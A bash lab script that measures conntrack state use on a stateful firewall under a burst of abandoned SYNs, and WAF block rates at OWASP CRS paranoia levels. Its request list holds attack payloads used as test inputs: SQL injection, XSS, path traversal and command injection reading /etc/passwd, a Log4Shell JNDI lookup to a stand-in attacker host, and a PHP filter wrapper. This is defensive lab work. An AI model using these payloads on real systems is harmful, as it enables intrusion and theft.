#!/usr/bin/env bash
# I9 lab: where a stateful firewall spends its state, and how a WAF trades blocked attacks against blocked customers.
#
#   A  Stateful firewall: client 10.81.0.10 -> fw (iptables, conntrack) -> server 10.82.0.10, which drops SYNs to
#      port 80. 20,000 abandoned connection attempts from the client: conntrack entries on fw with stateful rules,
#      then with the flow marked NOTRACK (stateless)
#   B  WAF: OWASP CRS 4.25.2 on ModSecurity (nginx) in front of a stand-in application. 8 attack requests and 10
#      legitimate-but-odd requests at blocking paranoia levels 1, 2 and 3, and at level 3 in DetectionOnly mode
#
# Needs: Docker. About 4 minutes. Writes out/i9-<timestamp>/.
set -euo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$HERE"
export MSYS_NO_PATHCONV=1
PY="$HERE/../../.venv/Scripts/python.exe"; [ -x "$PY" ] || PY="$HERE/../../.venv/bin/python"; [ -x "$PY" ] || PY=python3
IMG=nicolaka/netshoot:v0.17@sha256:7c6d613e96cbd29bc74f2d1d35035eeb2ec5e7b1cfbbc3277bd697bc3db7b40a
WAF=owasp/modsecurity-crs:4.25.2-nginx-alpine-202611300311-lts@sha256:def19e39c624e83149691624d6e915858e0b30ce390acaaa513fa9f7228972e7
OUT="out/i9-$(date +%Y%m%d-%H%M%S)"; mkdir -p "$OUT"
exec > >(tee "$OUT/run.log") 2>&1
down() { docker rm -f f-fw f-fwc f-fws f-waf f-app f-wc >/dev/null 2>&1 || true; for n in f-fwa f-fwb f-waf; do docker network rm $n >/dev/null 2>&1 || true; done; }
down; trap down EXIT
x() { local c=$1; shift; docker exec "f-$c" "$@"; }

echo "== A: stateful firewall"
# The client's packets for the server cross both networks; fabric.sh explains these options
NETOPTS=(-o com.docker.network.bridge.gateway_mode_ipv4=nat-unprotected -o com.docker.network.bridge.enable_ip_masquerade=false)
docker network create "${NETOPTS[@]}" --subnet 10.81.0.0/24 f-fwa >/dev/null
docker network create "${NETOPTS[@]}" --subnet 10.82.0.0/24 f-fwb >/dev/null
docker run -d --name f-fw --cap-add NET_ADMIN --sysctl net.ipv4.ip_forward=1 --network f-fwa --ip 10.81.0.2 "$IMG" sleep infinity >/dev/null
docker network connect --ip 10.82.0.2 f-fwb f-fw
docker run -d --name f-fwc --cap-add NET_ADMIN --network f-fwa --ip 10.81.0.10 "$IMG" sleep infinity >/dev/null
docker run -d --name f-fws --cap-add NET_ADMIN --network f-fwb --ip 10.82.0.10 "$IMG" sleep infinity >/dev/null
x fwc ip route add 10.82.0.0/24 via 10.81.0.2; x fws ip route add 10.81.0.0/24 via 10.82.0.2
x fws iptables -A INPUT -p tcp --dport 80 --syn -j DROP                   # the server ignores the SYNs
x fw sh -c 'iptables -P FORWARD DROP
  iptables -A FORWARD -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
  iptables -A FORWARD -p tcp --dport 80 -m conntrack --ctstate NEW -j ACCEPT
  iptables -A FORWARD -m conntrack --ctstate UNTRACKED -j ACCEPT'
docker cp fw_syn.py f-fwc:/fw_syn.py
{
  echo "conntrack_max $(x fw cat /proc/sys/net/netfilter/nf_conntrack_max)"
  echo "syn_sent_timeout_s $(x fw cat /proc/sys/net/netfilter/nf_conntrack_tcp_timeout_syn_sent)"
  echo "stateful_before $(x fw conntrack -C)"
  x fwc python3 /fw_syn.py 10.82.0.10 80 20000
  sleep 2
  echo "stateful_after $(x fw conntrack -C)"
  echo "states $(x fw conntrack -L 2>/dev/null | awk '{print $4}' | sort | uniq -c | sort -rn | sed -n 1,3p | tr -s ' \n' ' ')"
  x fw conntrack -F >/dev/null 2>&1 || true
  x fw sh -c 'iptables -t raw -A PREROUTING -p tcp --dport 80 -j NOTRACK; iptables -t raw -A PREROUTING -p tcp --sport 80 -j NOTRACK'
  echo "stateless_before $(x fw conntrack -C)"
  x fwc python3 /fw_syn.py 10.82.0.10 80 20000
  sleep 2
  echo "stateless_after $(x fw conntrack -C)"
} | tee "$OUT/firewall.txt"

echo "== B: WAF"
docker network create --subnet 10.83.0.0/24 f-waf >/dev/null
docker run -d --name f-app --network f-waf --ip 10.83.0.20 "$IMG" sleep infinity >/dev/null
docker cp lb_tools.py f-app:/lb_tools.py; docker exec -d f-app python3 /lb_tools.py ok 80
docker run -d --name f-wc --network f-waf --ip 10.83.0.10 "$IMG" sleep infinity >/dev/null
cat > "$OUT/requests.tsv" <<'EOF'
attack	sqli-tautology	id=1' OR '1'='1
attack	sqli-union	id=1 UNION SELECT username,password FROM users--
attack	xss-script	q=<script>alert(1)</script>
attack	path-traversal	file=../../../../etc/passwd
attack	cmd-injection	host=example.test;cat /etc/passwd
attack	log4shell-header	H:X-Api-Version: ${jndi:ldap://attacker.test/a}
attack	scanner-agent	H:User-Agent: sqlmap/1.8
attack	php-wrapper	page=php://filter/convert.base64-encode/resource=index.php
legit	search	q=running shoes size 10
legit	apostrophe-name	name=O'Reilly
legit	prose-select-from	comment=please select the red one from the list, not the blue one
legit	math	q=a+b<c and c>d
legit	email	email=first.last@example.test
legit	url-param	next=https://example.test/a?b=c&d=e
legit	semicolons	ids=1;2;3
legit	prose-drop-table	text=Please don't drop the table; set it by the window
legit	html-bold	bio=<b>Hello</b> I like <i>books</i>
legit	json-in-query	filter={"tags":["a","b"],"min":2}
EOF
waf() { # waf <tag> <paranoia> <engine>
  docker rm -f f-waf >/dev/null 2>&1 || true
  docker run -d --name f-waf --network f-waf --ip 10.83.0.30 -e BACKEND=http://10.83.0.20:80 -e PORT=8080 \
    -e BLOCKING_PARANOIA=$2 -e MODSEC_RULE_ENGINE=$3 "$WAF" >/dev/null
  for i in $(seq 1 60); do [ "$(x wc curl -s -o /dev/null -w '%{http_code}' http://10.83.0.30:8080/?q=ping)" = 200 ] && break; sleep 1; done
  while IFS=$'\t' read -r kind name req; do
    if [[ "$req" == H:* ]]; then code=$(x wc curl -s -o /dev/null -w '%{http_code}' -H "${req#H:}" http://10.83.0.30:8080/ || true)
    else code=$(x wc curl -s -o /dev/null -w '%{http_code}' -G --data-urlencode "$req" http://10.83.0.30:8080/ || true); fi
    printf '%s\t%s\t%s\t%s\n' "$1" "$kind" "$name" "$code"
  done < "$OUT/requests.tsv" | tee -a "$OUT/waf.tsv"
  echo "$1 logged_anomaly_exceeded $(docker logs f-waf 2>&1 | grep -c 'Inbound Anomaly Score Exceeded')" | tee -a "$OUT/waf-log.txt"
}
waf pl1 1 On
waf pl2 2 On
waf pl3 3 On
waf pl3-detect 3 DetectionOnly

"$PY" - "$OUT" <<'EOF' | tee "$OUT/summary.txt"
import collections, sys
d = sys.argv[1]
rows = [l.rstrip('\n').split('\t') for l in open(d + '/waf.tsv') if l.strip()]
s = collections.defaultdict(lambda: {'attack': 0, 'legit': 0})
blocked_legit = collections.defaultdict(list)
for tag, kind, name, code in rows:
    if code == '403':
        s[tag][kind] += 1
        if kind == 'legit':
            blocked_legit[tag].append(name)
for tag in ('pl1', 'pl2', 'pl3', 'pl3-detect'):
    print('%-11s attacks blocked %d/8, legitimate blocked %d/10 %s' % (tag, s[tag]['attack'], s[tag]['legit'], blocked_legit[tag]))
EOF

"$PY" - "$OUT" >"$OUT/checks.txt" <<'EOF'
import re, sys
d = sys.argv[1]
fw = dict(re.findall(r'^(\w+) (\d+)$', open(d + '/firewall.txt').read(), re.M))
sm = {l.split()[0]: l for l in open(d + '/summary.txt')}
n = lambda tag, kind: int(re.search(r'%s blocked (\d+)/' % ('attacks' if kind == 'attack' else 'legitimate'), sm[tag]).group(1))
logs = dict(re.findall(r'^(\S+) logged_anomaly_exceeded (\d+)$', open(d + '/waf-log.txt').read(), re.M))
checks = [
  ('stateful: 20,000 abandoned attempts left at least 19,000 conntrack entries on the firewall', int(fw['stateful_after']) - int(fw['stateful_before']) >= 19000),
  ('stateless (NOTRACK): the same 20,000 attempts added fewer than 100 entries', int(fw['stateless_after']) - int(fw['stateless_before']) < 100),
  ('PL1 blocked at least 6 of 8 attacks', n('pl1', 'attack') >= 6),
  ('every legitimate request that was not blocked reached the application (200)', all(l.rstrip().split('	')[3] in ('200', '403') for l in open(d + '/waf.tsv') if '	legit	' in l)),
  ('raising the paranoia level never blocked fewer attacks (PL1 <= PL2 <= PL3)', n('pl1', 'attack') <= n('pl2', 'attack') <= n('pl3', 'attack')),
  ('raising the paranoia level blocked more legitimate requests (PL3 > PL1)', n('pl3', 'legit') > n('pl1', 'legit')),
  ('DetectionOnly at PL3 blocked nothing but logged requests it would have blocked', n('pl3-detect', 'attack') == 0 and n('pl3-detect', 'legit') == 0 and int(logs['pl3-detect']) > 0),
]
for name, ok in checks:
    print(('PASS' if ok else 'FAIL') + '  ' + name)
print('%d/%d' % (sum(bool(ok) for _, ok in checks), len(checks)))
EOF
cat "$OUT/checks.txt"
grep -q "^FAIL" "$OUT/checks.txt" && exit 1 || exit 0
